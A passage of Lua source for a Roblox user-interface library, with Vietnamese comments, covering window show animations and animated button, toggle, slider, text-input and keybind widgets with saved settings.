		})
		On(t.Completed, function()
			if tok ~= self._tok then return end -- bi huy / bi de len
			-- [VA 2] UI da bi Unload trong luc animation chay
			if Library.Unloaded then
				self.Playing = false
				return
			end
			if main.Parent then
				main.Visible = false
				main.Size = W._hideSize
				main.Position = W._hidePos
				W._corner.CornerRadius = UDim.new(0, 8)
			end
			self._full = true
			self:_Ripple()
			self:_Pulse(1.28)
			task.delay(0.2, function()
				if tok ~= self._tok then return end
				self.Playing = false
				if onDone then onDone() end
			end)
		end)
	end)
end

function FlowAnim:Show(onDone)
	if Library.AnimOff then
		local W = self.Window
		local main = W.Main
		if not main.Parent then return end
		self:_Cancel()
		if not self._full and W._hideSize then
			main.Size, main.Position = W._hideSize, W._hidePos
		end
		W._corner.CornerRadius = UDim.new(0, 8)
		main.GroupTransparency = 0
		main.Visible = true
		self._full = true
		self.Playing = false
		if onDone then task.defer(onDone) end
		return
	end
	local W = self.Window
	local main = W.Main
	if not main.Parent then return end

	-- nhan lien tuc van duoc: huy animation dang chay, bat dau ngay tu trang thai hien tai
	local tok = self:_Cancel()
	self.Playing = true

	local gui = GetGui()
	local tc, ts = self:_TogglePos()
	local d = math.min(ts.X, ts.Y)
	local sc = W._uiScale and W._uiScale.Scale or 1

	-- Main dang o trang thai tu nhien thi lay size/pos hien tai lam goc
	if self._full then
		W._hideSize, W._hidePos = main.Size, main.Position
	end
	local size = W._hideSize or main.Size
	local pos = W._hidePos or main.Position
	local ga = gui.AbsoluteSize
	local center = Vector2.new(pos.X.Scale * ga.X + pos.X.Offset, pos.Y.Scale * ga.Y + pos.Y.Offset)
	local dur = Library.FlowDuration + 0.2

	-- chi dua ve dang "giot nuoc" khi UI dang an hoan toan; neu dang giua chung Hide thi bung tiep tu cho do
	if not main.Visible then
		main.Size = UDim2.fromOffset(d / sc, d / sc)
		main.Position = UDim2.fromOffset(tc.X, tc.Y)
		main.GroupTransparency = 1
		W._corner.CornerRadius = UDim.new(0, d / 2 / sc)
		main.Visible = true
	end
	self._full = false

	self:_Pulse(1.22)
	self:_Ripple()

	-- giot nuoc bay ra tu toggle
	local sx = (size.X.Offset > 0 and size.X.Offset or 580) * sc
	local sy = (size.Y.Offset > 0 and size.Y.Offset or 460) * sc
	for i = 1, 3 do
		local to = Vector2.new(center.X + (math.random() - 0.5) * sx * 0.6, center.Y + (math.random() - 0.5) * sy * 0.6)
		Droplet(tc, to, (i - 1) * 0.06, 0.4, math.random(12, 20), nil, true)
	end

	task.delay(0.1, function()
		if tok ~= self._tok then return end -- da co lan an/hien moi de len
		if Library.Unloaded or not main.Parent then
			self.Playing = false
			return
		end
		local info = TweenInfo.new(dur, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
		local t = self:_Play(main, info, { Size = size, Position = pos })
		self:_Play(W._corner, info, { CornerRadius = UDim.new(0, 8) })
		self:_Play(main, TweenInfo.new(dur * 0.6, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
			GroupTransparency = 0,
		})
		On(t.Completed, function()
			if tok ~= self._tok then return end -- bi huy / bi de len
			self._full = true
			self.Playing = false
			if onDone then onDone() end
		end)
	end)
end

----------------------------------------------------------------------
-- Option object
----------------------------------------------------------------------
local function NewOption(kind, cfg)
	local o = { Type = kind, Callback = cfg.Callback, Changed = {} }
	function o:OnChanged(fn) table.insert(self.Changed, fn) end
	return o
end

local function Fire(o, ...)
	if o.Callback then task.spawn(o.Callback, ...) end
	for _, f in ipairs(o.Changed) do task.spawn(f, ...) end
	if o.Idx ~= nil then Library:_QueueSave() end
end

----------------------------------------------------------------------
-- Element base
----------------------------------------------------------------------
-- Thu tu hien thi co dinh cho moi container (de co the nhac element ra / tra lai dung cho khi tim kiem)
local function NextOrder(parent)
	local n = (parent:GetAttribute("_n") or 0) + 1
	parent:SetAttribute("_n", n)
	return n
end

-- Tim ten + so thu tu cua tab chua element nay
local function TabInfo(inst)
	local p = inst
	while p do
		local t = p:GetAttribute("TabTitle")
		if t then return t, p:GetAttribute("TabIndex") or 0 end
		p = p.Parent
	end
	return "", 0
end

local function Element(parent, title, desc, rightW, icon)
	local order = NextOrder(parent)
	local el = Create("Frame", {
		Parent = parent, Size = UDim2.new(1, 0, 0, 34), AutomaticSize = Enum.AutomaticSize.Y, LayoutOrder = order,
		BackgroundColor3 = Theme.Element, BackgroundTransparency = 0.87, BorderSizePixel = 0,
	}, { Corner(6), Stroke(Theme.ElementBorder, 1, 0.5) })

	local leftPad = 12
	if icon and icon ~= "" then
		if tonumber(icon) then icon = "rbxassetid://" .. icon end
		Create("ImageLabel", {
			Parent = el, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 12, 0.5, 0),
			Size = UDim2.fromOffset(18, 18), BackgroundTransparency = 1, Image = icon, ImageColor3 = Theme.Text,
		})
		leftPad = 42
	end

	local holder = Create("Frame", {
		Parent = el, Position = UDim2.fromOffset(leftPad, 0),
		Size = UDim2.new(1, -(leftPad + 12 + (rightW or 0)), 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundTransparency = 1,
	}, {
		Create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 2) }),
		Create("UIPadding", { PaddingTop = UDim.new(0, 10), PaddingBottom = UDim.new(0, 10) }),
	})
	local titleLbl = NewLabel(holder, title or "", 13, Enum.FontWeight.Regular, Theme.Text, 0, { LayoutOrder = 1 })
	local descLbl = NewLabel(holder, desc or "", 11, Enum.FontWeight.Regular, Theme.Text, 0.4, {
		LayoutOrder = 2, Visible = (desc ~= nil and desc ~= ""),
	})
	local tabTitle, tabIdx = TabInfo(parent)
	table.insert(Registry, {
		el = el, parent = parent, order = order,
		title = title or "", desc = desc or "",
		tabTitle = tabTitle, tabIdx = tabIdx, idx = #Registry + 1,
	})
	return el, titleLbl, descLbl, holder
end

local function HitOverlay(el, onClick, onDown, onUp, onLeave)
	local hit = Create("TextButton", {
		Parent = el, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "",
		AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 10,
	})
	Connect(hit.MouseEnter, function() Tween(el, 0.1, { BackgroundTransparency = 0.83 }) end)
	Connect(hit.MouseLeave, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.87 })
		if onLeave then onLeave() end
	end)
	Connect(hit.MouseButton1Down, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.9 })
		if onDown then onDown() end
	end)
	Connect(hit.MouseButton1Up, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.83 })
		if onUp then onUp() end
	end)
	Connect(hit.MouseButton1Click, onClick)
	return hit
end

-- NUT KIEU "BUTTON" dung chung (Dropdown / Keybind / SliderDropdown): vien thuoc kinh, giu = phong to + thau kinh
-- (sac cau vong), nha = bung ve + tia sang. Tra ve box, stroke cua box, va ctl { Down, Up(fire) } de noi them su kien ngoai.
local function LiquidBox(parent, W, H, text, rightPad, onClick)
	local white = Color3.new(1, 1, 1)
	local box = Create("TextButton", {
		Parent = parent, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(1, -((rightPad or 12) + W / 2), 0.5, 0),
		Size = UDim2.fromOffset(W, H), BackgroundColor3 = white, BackgroundTransparency = 0.86,
		Text = text or "", TextSize = 12, FontFace = GetFont(Enum.FontWeight.Medium),
		TextColor3 = Theme.Text, AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 5,
	}, { Round(), Stroke(white, 1, 0.75) })
	local bstroke = box:FindFirstChildOfClass("UIStroke")
	local bscale = Create("UIScale", { Parent = box, Scale = 1 })
	local flash = Create("Frame", {
		Parent = box, Size = UDim2.fromScale(1, 1), BackgroundColor3 = white, BackgroundTransparency = 1,
		BorderSizePixel = 0, ZIndex = 6,
	}, { Round() })
	local BFX = LensFX(box, UDim.new(1, 0))

	local held = false
	Library:_LensRegister(box, { On = function() return held end })
	local ctl = {}
	function ctl.Down()
		held = true
		if Library.AnimOff then
			box.BackgroundTransparency = 0.7
			return
		end
		TweenS(bscale, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.16 })
		Tween(box, 0.2, { BackgroundTransparency = 0.66 })
		Tween(bstroke, 0.2, { Transparency = 0.5 })
		BFX:Set(1)
	end
	function ctl.Up(fire)
		if not held then return end
		held = false
		if Library.AnimOff then
			box.BackgroundTransparency = 0.86
			return
		end
		TweenS(bscale, 0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
		Tween(box, 0.3, { BackgroundTransparency = 0.86 })
		Tween(bstroke, 0.3, { Transparency = 0.75 })
		BFX:Set(0)
		if fire then
			flash.BackgroundTransparency = 0.55
			Tween(flash, 0.45, { BackgroundTransparency = 1 })
		end
	end
	Connect(box.MouseButton1Down, ctl.Down)
	Connect(box.MouseLeave, function() ctl.Up(false) end)
	Connect(box.MouseButton1Click, function()
		ctl.Up(true)
		if onClick then onClick() end
	end)
	-- tha chuot / tay ra ngoai: khong chay, chi tra nut ve
	Connect(UIS.InputEnded, function(i)
		if not held or not IsPress(i) then return end
		task.delay(0.08, function() ctl.Up(false) end)
	end)
	return box, bstroke, ctl
end

-- Khoa cuon cua trang (ScrollingFrame cha) trong luc keo slider, de truot tay len/xuong khong keo ca UI
local function LockScroll(inst)
	local sf = inst:FindFirstAncestorOfClass("ScrollingFrame")
	if sf then sf.ScrollingEnabled = false end
	return sf
end
local function UnlockScroll(sf)
	if sf and sf.Parent then sf.ScrollingEnabled = true end
end

-- Mui ten (2 net) dung chung, xoay 180 do khi mo
local function Chevron(parent, pos, anchor)
	local chev = Create("Frame", {
		Parent = parent, AnchorPoint = anchor or Vector2.new(0.5, 0.5), Position = pos or UDim2.fromScale(0.5, 0.5),
		Size = UDim2.fromOffset(10, 10), BackgroundTransparency = 1, ZIndex = 7,
	})
	for _, c in ipairs({ { -2.1, 45 }, { 2.1, -45 } }) do
		Create("Frame", {
			Parent = chev, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, c[1], 0.5, 1),
			Size = UDim2.fromOffset(6, 1), Rotation = c[2], BackgroundColor3 = Theme.Text, BackgroundTransparency = 0.2,
			BorderSizePixel = 0, ZIndex = 7,
		})
	end
	return chev
end

----------------------------------------------------------------------
-- Elements mixin
----------------------------------------------------------------------
local Elements = {}
Elements.__index = Elements

function Elements:AddParagraph(cfg)
	local el, t, d = Element(self.Container, cfg.Title, cfg.Content or "", 0, cfg.Icon)
	d.Visible = true
	d.TextTransparency = 0.3
	local P = {}
	function P:SetTitle(v) t.Text = v end
	function P:SetDesc(v) d.Text = v end
	return P
end

-- BUTTON (liquid): chi o "nut" ben phai moi bam duoc (bam cho khac tren hang khong chay).
-- Giu = nut phong to thanh thau kinh (vien sac cau vong, bop meo vat the phia sau), nha = bung ve + tia sang.
function Elements:AddButton(cfg)
	local el = Element(self.Container, cfg.Title, cfg.Description, 104, cfg.Icon)
	local BW, BH = 88, 28
	local white = Color3.new(1, 1, 1)
	local box = Create("TextButton", {
		Parent = el, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(1, -(12 + BW / 2), 0.5, 0),
		Size = UDim2.fromOffset(BW, BH), BackgroundColor3 = white, BackgroundTransparency = 0.86,
		Text = cfg.ButtonText or "Click", TextSize = 12, FontFace = GetFont(Enum.FontWeight.Medium),
		TextColor3 = Theme.Text, AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 5,
	}, { Round(), Stroke(white, 1, 0.75) })
	local bstroke = box:FindFirstChildOfClass("UIStroke")
	local bscale = Create("UIScale", { Parent = box, Scale = 1 })
	local flash = Create("Frame", {
		Parent = box, Size = UDim2.fromScale(1, 1), BackgroundColor3 = white, BackgroundTransparency = 1,
		BorderSizePixel = 0, ZIndex = 6,
	}, { Round() })
	local BFX = LensFX(box, UDim.new(1, 0))

	local held = false
	Library:_LensRegister(box, { On = function() return held end })
	local function Down()
		held = true
		if Library.AnimOff then
			box.BackgroundTransparency = 0.7
			return
		end
		TweenS(bscale, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.16 })
		Tween(box, 0.2, { BackgroundTransparency = 0.66 })
		Tween(bstroke, 0.2, { Transparency = 0.5 })
		BFX:Set(1)
	end
	local function Up(fire)
		if not held then return end
		held = false
		if Library.AnimOff then
			box.BackgroundTransparency = 0.86
			return
		end
		TweenS(bscale, 0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
		Tween(box, 0.3, { BackgroundTransparency = 0.86 })
		Tween(bstroke, 0.3, { Transparency = 0.75 })
		BFX:Set(0)
		if fire then
			flash.BackgroundTransparency = 0.55
			Tween(flash, 0.45, { BackgroundTransparency = 1 })
		end
	end
	Connect(box.MouseButton1Down, Down)
	Connect(box.MouseLeave, function() Up(false) end)
	Connect(box.MouseButton1Click, function()
		Up(true)
		if cfg.Callback then task.spawn(cfg.Callback) end
	end)
	-- tha chuot / tay ra ngoai nut: khong chay, chi tra nut ve
	Connect(UIS.InputEnded, function(i)
		if not held or not IsPress(i) then return end
		task.delay(0.08, function() Up(false) end)
	end)
	local B = {}
	function B:SetText(v) box.Text = tostring(v) end
	return B
end

-- TOGGLE (liquid): chi bam DUNG cong tac moi chay. Co the BAM (gat) hoac GIU + KEO nut sang ben kia.
-- Giu = nut phong to thanh thau kinh (sac cau vong, bop meo vat phia sau); mau doi theo vi tri nut
-- (bat = xanh, tat = trang). Do hoa thap nhat: doi tuc thi, khong hoat anh.
function Elements:AddToggle(idx, cfg)
	local T = NewOption("Toggle", cfg)
	T.Value = false
	local el = Element(self.Container, cfg.Title, cfg.Description, 64, cfg.Icon)
	local TW, TH = 46, 28   -- cong tac
	local KN = 24           -- nut luc nghi
	local LW, LH = 40, 30   -- nut luc phong to (kinh)
	local PAD = 2
	local white, black = Color3.new(1, 1, 1), Color3.new(0, 0, 0)
	local CMIN, CMAX = PAD + KN / 2, TW - PAD - KN / 2 -- tam nut o ben trai / ben phai
	local function Center(on) return on and CMAX or CMIN end
	local function ColorAt(p) return Theme.ToggleOffLiquid:Lerp(Theme.ToggleOnLiquid, p) end

	local track = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(TW, TH), BackgroundColor3 = Theme.ToggleOffLiquid, BorderSizePixel = 0,
	}, { Round(), Stroke(white, 1, 0.8) })
	local knob = Create("Frame", {
		Parent = track, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, CMIN, 0.5, 0),
		Size = UDim2.fromOffset(KN, KN), BackgroundColor3 = white, BorderSizePixel = 0, ZIndex = 3,
	}, { Round() })
	local knobStroke = Stroke(black, 1, 0.85)
	knobStroke.Parent = knob
	local KFX = LensFX(knob, UDim.new(1, 0))

	local lensOn = false
	Library:_LensRegister(knob, { On = function() return lensOn end })

	local function Colors(instant)
		local col = T.Value and Theme.ToggleOnLiquid or Theme.ToggleOffLiquid
		if instant then track.BackgroundColor3 = col else Tween(track, 0.3, { BackgroundColor3 = col }) end
	end
	-- nut ve dang dac, dung vi tri (co the dang tu "kinh" truot sang)
	local function Settle(instant)
		lensOn = false
		local pos = UDim2.new(0, Center(T.Value), 0.5, 0)
		if instant or Library.AnimOff then
			knob.Position, knob.Size, knob.BackgroundTransparency = pos, UDim2.fromOffset(KN, KN), 0
			knobStroke.Color, knobStroke.Transparency, knobStroke.Thickness = black, 0.85, 1
		else
			TweenS(knob, 0.42, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
				Position = pos, Size = UDim2.fromOffset(KN, KN), BackgroundTransparency = 0,
			})
			Tween(knobStroke, 0.25, { Color = black, Transparency = 0.85, Thickness = 1 })
		end
		KFX:Set(0, instant)
	end
	local function GrowLens()
		if Library.AnimOff or lensOn then return end
		lensOn = true
		TweenS(knob, 0.28, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(LW, LH), BackgroundTransparency = 0.5,
		})
		Tween(knobStroke, 0.2, { Color = white, Transparency = 0.6, Thickness = 1 })
		KFX:Set(1)
	end

	function T:SetValue(v, force)
		v = v and true or false
		if v == self.Value and not force then return end
		self.Value = v
		local instant = (force == true and not T._ready)
		Colors(instant)
		Settle(instant)
		Fire(self, v)
	end

	-- chi cong tac moi nhan duoc (rong hon mot chut cho de bam tren dien thoai)
	local hit = Create("TextButton", {
		Parent = track, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(1, 14, 1, 14), BackgroundTransparency = 1, Text = "", AutoButtonColor = false,
		BorderSizePixel = 0, ZIndex = 10,
	})
	local pressed, dragging, pending, downX, downAt = false, false, false, 0, 0
	local function Prog()
		local sc = Library._uiScale or 1
		local cx = (knob.AbsolutePosition.X + knob.AbsoluteSize.X / 2 - track.AbsolutePosition.X) / sc
		return math.clamp((cx - CMIN) / (CMAX - CMIN), 0, 1)
	end
	Connect(hit.InputBegan, function(i)
		if not IsPress(i) or pending then return end
		pressed, dragging, downX, downAt = true, false, i.Position.X, os.clock()
		GrowLens()
	end)
	-- giu + keo: nut kinh chay theo ngon tay, mau doi theo vi tri
	Connect(UIS.InputChanged, function(i)
		if not pressed then return end
		if i.UserInputType ~= Enum.UserInputType.MouseMovement and i.UserInputType ~= Enum.UserInputType.Touch then return end
		if not dragging and math.abs(i.Position.X - downX) > 3 then dragging = true end
		if dragging and not Library.AnimOff then
			local sc = Library._uiScale or 1
			local cx = math.clamp((i.Position.X - track.AbsolutePosition.X) / sc, CMIN, CMAX)
			knob.Position = UDim2.new(0, cx, 0.5, 0)
			track.BackgroundColor3 = ColorAt((cx - CMIN) / (CMAX - CMIN))
		end
	end)
	-- tha (o dau cung duoc): keo qua nua cong tac -> doi, bam nhanh -> gat
	Connect(UIS.InputEnded, function(i)
		if not pressed or not IsPress(i) then return end
		pressed = false
		local wasDrag = dragging and not Library.AnimOff
		dragging = false
		local newV
		if wasDrag then newV = Prog() > 0.5 else newV = not T.Value end
		if newV == T.Value then
			Colors(false)
			Settle(false)
			return
		end
		if Library.AnimOff or wasDrag then
			T:SetValue(newV)
			return
		end
		-- bam nhanh: giu thau kinh phong to xong moi gat
		GrowLens()
		local remain = 0.14 * (Library.AnimScale or 1) - (os.clock() - downAt)
		if remain > 0.01 then
			pending = true
			task.delay(remain, function()
				pending = false
				T:SetValue(newV)
			end)
		else
			T:SetValue(newV)
		end
	end)

	local saved = ConfigValue(idx)
	if type(saved) ~= "boolean" then saved = cfg.Default or false end
	T:SetValue(saved, true)
	T._ready = true
	T.Idx = idx
	Library.Options[idx] = T
	return T
end

-- SLIDER (liquid): thanh mong, nut keo dang vien thuoc; giu/keo = nut phong to thanh thau kinh (sac cau vong,
-- bop meo vat phia sau). O so ben phai bam vao de go gia tri.
function Elements:AddSlider(idx, cfg)
	local S = NewOption("Slider", cfg)
	S.Min, S.Max, S.Rounding = cfg.Min or 0, cfg.Max or 100, cfg.Rounding or 0
	S.Value = S.Min
	local suffix = cfg.Suffix or ""
	local el, _, _, holder = Element(self.Container, cfg.Title, cfg.Description, 0, cfg.Icon)
	local white, black = Color3.new(1, 1, 1), Color3.new(0, 0, 0)
	local KW, KH = 22, 16      -- nut luc nghi
	local LW, LH = 38, 28      -- nut luc phong to (kinh)

	local row = Create("Frame", {
		Parent = holder, LayoutOrder = 3, Size = UDim2.new(1, 0, 0, 34), BackgroundTransparency = 1,
	})
	local editing = false
	-- O so: vien thuoc kinh, bam vao de nhap gia tri tuy chon
	local valLbl = Create("TextBox", {
		Parent = row, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0),
		Size = UDim2.fromOffset(60, 24), BackgroundColor3 = white, BackgroundTransparency = 0.9,
		BorderSizePixel = 0, Text = "", ClearTextOnFocus = false, TextSize = 12, FontFace = GetFont(Enum.FontWeight.Medium),
		TextColor3 = Theme.Text, TextXAlignment = Enum.TextXAlignment.Center, ClipsDescendants = true,
	}, { Round(), Stroke(white, 1, 0.8) })
	local valStroke = valLbl:FindFirstChildOfClass("UIStroke")
	local rail = Create("Frame", {
		Parent = row, Size = UDim2.new(1, -68, 1, 0), BackgroundTransparency = 1,
	})
	-- thanh: hai dau la tam nut o hai dau
	local line = Create("Frame", {
		Parent = rail, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(1, -KW, 0, 6), BackgroundColor3 = white, BackgroundTransparency = 0.82, BorderSizePixel = 0,
	}, { Round() })
	local fill = Create("Frame", {
		Parent = line, Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
	}, { Round() })
	local dot = Create("Frame", {
		Parent = line, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 0, 0.5, 0),
		Size = UDim2.fromOffset(KW, KH), BackgroundColor3 = white, BorderSizePixel = 0, ZIndex = 3,
	}, { Round(), Stroke(black, 1, 0.85) })
	local dotStroke = dot:FindFirstChildOfClass("UIStroke")
	local DFX = LensFX(dot, UDim.new(1, 0))
	local lensOn = false
	Library:_LensRegister(dot, { On = function() return lensOn end })

	local function Rnd(n)
		local m = 10 ^ S.Rounding
		return math.floor(n * m + 0.5) / m
	end
	function S:SetValue(v, force, smooth)
		v = Rnd(math.clamp(tonumber(v) or S.Min, S.Min, S.Max))
		local changed = v ~= self.Value
		self.Value = v
		local frac = (S.Max == S.Min) and 0 or (v - S.Min) / (S.Max - S.Min)
		if not editing then valLbl.Text = tostring(v) .. suffix end
		local dp = UDim2.new(frac, 0, 0.5, 0)
		local fs = UDim2.new(frac, 0, 1, 0)
		if smooth then
			TweenS(dot, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Position = dp })
			TweenS(fill, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Size = fs })
		else
			dot.Position = dp
			fill.Size = fs
		end
		if changed or force then Fire(self, v) end
	end

	do
		local valHover = false
		Connect(valLbl.MouseEnter, function()
			valHover = true
			if not editing then Tween(valLbl, 0.15, { BackgroundTransparency = 0.84 }) end
		end)
		Connect(valLbl.MouseLeave, function()
			valHover = false
			if not editing then Tween(valLbl, 0.15, { BackgroundTransparency = 0.9 }) end
		end)
		Connect(valLbl.Focused, function()
			editing = true
			valLbl.Text = "" -- xoa so cu, nguoi choi go so moi luon
			Tween(valLbl, 0.15, { BackgroundTransparency = 0.78 })
			Tween(valStroke, 0.2, { Transparency = 0.3, Thickness = 1.5 })
		end)
		Connect(valLbl.FocusLost, function()
			editing = false
			local n = tonumber(valLbl.Text)
			if n then
				S:SetValue(n, false, true)
			end
			valLbl.Text = tostring(S.Value) .. suffix
			Tween(valLbl, 0.15, { BackgroundTransparency = valHover and 0.84 or 0.9 })
			Tween(valStroke, 0.2, { Transparency = 0.8, Thickness = 1 })
		end)
		Connect(valLbl:GetPropertyChangedSignal("Text"), function()
			if not editing then return end
			local clean = valLbl.Text:gsub("[^%d%.%-]", "")
			if clean ~= valLbl.Text then valLbl.Text = clean end
		end)
	end

	local dragging, hovering = false, false
	local dragInput, grabOff, lockedSF = nil, 0, nil
	local function Grow(on)
		if on then
			lensOn = true
			TweenS(dot, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(LW, LH), BackgroundTransparency = 0.5,
			})
			Tween(dotStroke, 0.2, { Color = white, Transparency = 0.6 })
			DFX:Set(1)
		else
			lensOn = false
			local w, h = KW, KH
			if hovering then w, h = KW + 3, KH + 2 end
			TweenS(dot, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(w, h), BackgroundTransparency = 0,
			})
			Tween(dotStroke, 0.25, { Color = black, Transparency = 0.85 })
			DFX:Set(0)
		end
	end
	local function FromX(x)
		local w = line.AbsoluteSize.X
		if w <= 0 then return end
		local frac = math.clamp((x + grabOff - line.AbsolutePosition.X) / w, 0, 1)
		S:SetValue(S.Min + (S.Max - S.Min) * frac, false, true)
	end
	local function EndDrag()
		if not dragging then return end
		dragging, dragInput = false, nil
		UnlockScroll(lockedSF)
		lockedSF = nil
		Grow(false)
	end
	-- CHI NUT KEO moi bat dau keo duoc (bam vao thanh khong nhay nut toi do). Vung bam rong hon nut mot chut.
	local dotHit = Create("TextButton", {
		Parent = dot, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(1, 16, 1, 22), BackgroundTransparency = 1, Text = "", AutoButtonColor = false,
		BorderSizePixel = 0, ZIndex = 10,
	})
	Connect(dotHit.MouseEnter, function()
		hovering = true
		if not dragging then Grow(false) end
	end)
	Connect(dotHit.MouseLeave, function()
		hovering = false
		if not dragging then Grow(false) end
	end)
	Connect(dotHit.InputBegan, function(i)
		if not IsPress(i) or dragging then return end
		dragging, dragInput = true, i
		-- giu nguyen do lech giua ngon tay va tam nut: khong bi giat khi bat dau keo
		grabOff = (dot.AbsolutePosition.X + dot.AbsoluteSize.X / 2) - i.Position.X
		lockedSF = LockScroll(el) -- truot tay len/xuong de nhin so: khong keo trang
		Grow(true)
	end)
	-- chi theo DUNG ngon tay (hoac chuot) da bat dau keo; ngon tay khac cham vao khong anh huong
	Connect(UIS.InputChanged, function(i)
		if not dragging then return end
		if dragInput.UserInputType == Enum.UserInputType.Touch then
			if i ~= dragInput then return end
		elseif i.UserInputType ~= Enum.UserInputType.MouseMovement then
			return
		end
		FromX(i.Position.X)
	end)
	Connect(UIS.InputEnded, function(i)
		if not dragging then return end
		if i == dragInput or (dragInput.UserInputType == Enum.UserInputType.MouseButton1 and i.UserInputType == Enum.UserInputType.MouseButton1) then
			EndDrag()
		end
	end)
	local saved = ConfigValue(idx)
	if type(saved) ~= "number" then saved = cfg.Default or S.Min end
	S:SetValue(saved, true)
	S.Idx = idx
	Library.Options[idx] = S
	return S
end

-- INPUT (liquid): o nhap dang vien thuoc kinh; focus = vien sang len, sac cau vong, nay nhe
function Elements:AddInput(idx, cfg)
	local I = NewOption("Input", cfg)
	local saved = ConfigValue(idx)
	I.Value = (saved ~= nil) and tostring(saved) or (cfg.Default or "")
	local el = Element(self.Container, cfg.Title, cfg.Description, 176, cfg.Icon)
	local white = Color3.new(1, 1, 1)
	local box = Create("Frame", {
		Parent = el, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -12, 0.5, 0),
		Size = UDim2.fromOffset(160, 28), BackgroundColor3 = white, BackgroundTransparency = 0.9, BorderSizePixel = 0,
	}, { Round(), Stroke(white, 1, 0.8) })
	local boxStroke = box:FindFirstChildOfClass("UIStroke")
	local bscale = Create("UIScale", { Parent = box, Scale = 1 })
	local BFX = LensFX(box, UDim.new(1, 0))
	local tb = Create("TextBox", {
		Parent = box, Position = UDim2.fromOffset(12, 0), Size = UDim2.new(1, -24, 1, 0), BackgroundTransparency = 1,
		ClearTextOnFocus = false, Text = I.Value, PlaceholderText = cfg.Placeholder or "",
		PlaceholderColor3 = Color3.fromRGB(170, 170, 182), TextColor3 = Theme.Text, TextSize = 12,
		FontFace = GetFont(), TextXAlignment = Enum.TextXAlignment.Left, ClipsDescendants = true,
	})
	-- bam vao o nhap: xoa text cu; neu bo ra ma chua go gi thi tra lai gia tri cu
	local prevText, typed, restoreTo = I.Value, false, nil
	Connect(tb.Focused, function()
		prevText, typed = I.Value, false
		tb.Text = ""
		Tween(box, 0.2, { BackgroundTransparency = 0.82 })
		Tween(boxStroke, 0.2, { Transparency = 0.35, Thickness = 1.5 })
		TweenS(bscale, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.04 })
		BFX:Set(0.7)
	end)
	Connect(tb.FocusLost, function()
		Tween(box, 0.2, { BackgroundTransparency = 0.9 })
		Tween(boxStroke, 0.2, { Transparency = 0.8, Thickness = 1 })
		TweenS(bscale, 0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Scale = 1 })
		BFX:Set(0)
		if not typed then
			if tb.Text ~= prevText then
				restoreTo = prevText
				tb.Text = prevText
			end
			I.Value = prevText
			return
		end
		I.Value = tb.Text
		if cfg.Finished then Fire(I, I.Value) end
	end)
	Connect(tb:GetPropertyChangedSignal("Text"), function()
		if cfg.Numeric then
			local clean = tb.Text:gsub("[^%d%.%-]", "")
			if clean ~= tb.Text then tb.Text = clean return end
		end
		if restoreTo ~= nil and tb.Text == restoreTo then restoreTo = nil return end
		if tb:IsFocused() and not typed then
			if tb.Text == "" then return end
			typed = true
		end
		I.Value = tb.Text
		if not cfg.Finished then Fire(I, I.Value) end
	end)
	function I:SetValue(v) tb.Text = tostring(v) end
	if saved ~= nil then Fire(I, I.Value) end
	I.Idx = idx
	Library.Options[idx] = I
	return I
end

-- KEYBIND: bam vao -> xoa phim cu, hien "..." mo; nhan phim bat ky de gan phim moi
local KeyDisplay = {
	LeftControl = "Left Ctrl", RightControl = "Right Ctrl",
	LeftShift = "Left Shift", RightShift = "Right Shift",
	LeftAlt = "Left Alt", RightAlt = "Right Alt",
	Return = "Enter", Backspace = "Backspace", Escape = "Esc",
}
local function KeyLabel(name) return KeyDisplay[name] or name end

function Elements:AddKeybind(idx, cfg)
	local K = NewOption("Keybind", cfg)
	-- Value luon la TEN phim (string) de luu JSON duoc
	local function Valid(v)
		if typeof(v) == "EnumItem" then v = v.Name end
		if type(v) ~= "string" then return nil end
		local ok, kc = pcall(function() return Enum.KeyCode[v] end)
		if ok and kc and kc ~= Enum.KeyCode.Unknown then return kc.Name end
		return nil
	end
	K.Value = Valid(ConfigValue(idx)) or Valid(cfg.Default) or "LeftControl"

	local el = Element(self.Container, cfg.Title, cfg.Description, 118, cfg.Icon)
